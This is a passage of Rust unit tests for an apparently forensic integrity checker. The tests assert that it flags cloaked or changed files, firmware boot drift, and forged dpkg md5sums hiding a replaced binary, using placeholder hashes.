            "utc_epoch_ns": 1_700_003_600_000_000_000u64,
            "tier_a_inventory": [
                {
                    "path": "/usr/bin/sudo",
                    "ino": 43,
                    "size": 4096,
                    "ctime_ns": 1_700_000_500_000_000_000u64,
                    "sha256": "c".repeat(64)
                }
            ]
        });
        let mut fw_obs = Map::new();
        fw_obs.insert("efi_secure_boot".to_string(), Value::from(0));

        let rep = triangulate_crossview(
            Some(&v_live),
            &v_off,
            Some(&v_prev),
            None,
            Some(&fw_obs),
            true,
        );
        assert_eq!(rep.verdict, Verdict::CriticalCompromise);
        for code in [
            "CV_CLOAKED_FILE",
            "CV_CLOAKED_CONTENT",
            "CV_CLOAKED_SIZE",
            "CV_UNVERIFIED_OFFLINE_CHANGE",
            "CV_PHANTOM_LIVE_ENTRY",
            "CV_FIRMWARE_BOOT_DRIFT",
        ] {
            assert!(
                rep.indicators.contains(&code.to_string()),
                "missing indicator {code} in {:?}",
                rep.indicators
            );
        }
    }

    #[test]
    fn test_v_pkg_trust_circularity_forged_md5sums_vs_external_anchor() {
        let t_snap = 1_700_007_200_000_000_000u64;
        let t_pre = 1_700_000_300_000_000_000u64;
        let t_post = t_snap + 60_000_000_000;

        // Attacker replaces /usr/bin/jq AND edits /var/lib/dpkg/info/jq.md5sums on disk
        let trojan_md5 = "f".repeat(32);
        let trojan_sha = "e".repeat(64);
        let mut off_forged = OfflineView::default();
        off_forged.files.insert(
            "/usr/bin/jq".to_string(),
            TierAEntry {
                vol: "root".to_string(),
                path: "/usr/bin/jq".to_string(),
                ino: 20,
                file_type: "reg".to_string(),
                size: 8192,
                mode: "0100755".to_string(),
                ctime_ns: t_post,
                mtime_ns: t_post,
                crtime_ns: t_post,
                sha256: Some(trojan_sha),
                md5: Some(trojan_md5.clone()),
                ..TierAEntry::default()
            },
        );
        off_forged.files.insert(
            "/var/lib/dpkg/info/jq.md5sums".to_string(),
            TierAEntry {
                vol: "root".to_string(),
                path: "/var/lib/dpkg/info/jq.md5sums".to_string(),
                ino: 21,
                file_type: "reg".to_string(),
                size: 64,
                mode: "0100644".to_string(),
                ctime_ns: t_post,
                mtime_ns: t_post,
                crtime_ns: t_post,
                sha256: Some("9".repeat(64)),
                md5: Some("8".repeat(32)),
                ..TierAEntry::default()
            },
        );
        off_forged.dpkg_pkg_view.insert(
            "/usr/bin/jq".to_string(),
            PkgEntry {
                pkg: "jq".to_string(),
                md5: Some(trojan_md5.clone()),
                sha256: None,
                size: None,
            },
        );

        let v_live = json!({
            "schema": SNAPSHOT_SCHEMA,
            "quiesced": false,
            "utc_epoch_ns": t_snap,
            "tier_a_inventory": [
                {
                    "path": "/usr/bin/jq",
                    "ino": 10,
                    "size": 4096,
                    "mtime_ns": t_pre,
                    "ctime_ns": t_pre,
                    "sha256": "1".repeat(64)
                },
                {
                    "path": "/var/lib/dpkg/info/jq.md5sums",
                    "ino": 11,
                    "size": 60,
                    "mtime_ns": t_pre,
                    "ctime_ns": t_pre,
                    "sha256": "2".repeat(64)
                }
            ]
        });

        // (a) Without external anchor: forged on-disk .md5sums MUST NOT grant BENIGN_UPDATE_DRIFT!
        let rep_forged = triangulate_crossview(Some(&v_live), &off_forged, None, None, None, true);
        assert_eq!(rep_forged.verdict, Verdict::CriticalCompromise);
        assert_eq!(rep_forged.benign_churn_suppressed, 0);
        assert!(
            rep_forged
                .indicators
                .contains(&"CV_DPKG_FORGERY_DETECTED".to_string()),
            "expected CV_DPKG_FORGERY_DETECTED in {:?}",
            rep_forged.indicators
        );

        // (b) With genuine ExternalVerified OpenPGP anchor matching the updated package -> BENIGN_UPDATE_DRIFT!
        let mut ext_anchor_view = PkgView::new();
        ext_anchor_view.insert(
            "/usr/bin/jq".to_string(),
            PkgEntry {
                pkg: "jq".to_string(),
                md5: Some(trojan_md5),
                sha256: None,
                size: None,
            },
        );
        let rep_anchored = triangulate_crossview(
            Some(&v_live),
            &off_forged,
            None,
            Some(PkgSource::Anchored {
                view: &ext_anchor_view,
                trust: PkgTrustLevel::ExternalVerified,
            }),
            None,
            true,
        );
        assert_eq!(rep_anchored.verdict, Verdict::Clean);
        assert_eq!(rep_anchored.finding_count, 0);
        assert_eq!(rep_anchored.benign_churn_suppressed, 2);

        // (c) ExternalVerified anchor disagrees with on-disk forged .md5sums -> CV_DPKG_FORGERY_DETECTED!
        let mut honest_anchor = PkgView::new();
        honest_anchor.insert(
            "/usr/bin/jq".to_string(),
            PkgEntry {
                pkg: "jq".to_string(),
                md5: Some("0".repeat(32)),
                sha256: None,
                size: None,
            },
        );
        let rep_mismatch = triangulate_crossview(
            Some(&v_live),
            &off_forged,
            None,
            Some(PkgSource::Anchored {
                view: &honest_anchor,
                trust: PkgTrustLevel::ExternalVerified,
            }),
            None,
            true,
        );
        assert_eq!(rep_mismatch.verdict, Verdict::CriticalCompromise);
        assert!(rep_mismatch
            .indicators
            .contains(&"CV_DPKG_FORGERY_DETECTED".to_string()));
    }
}
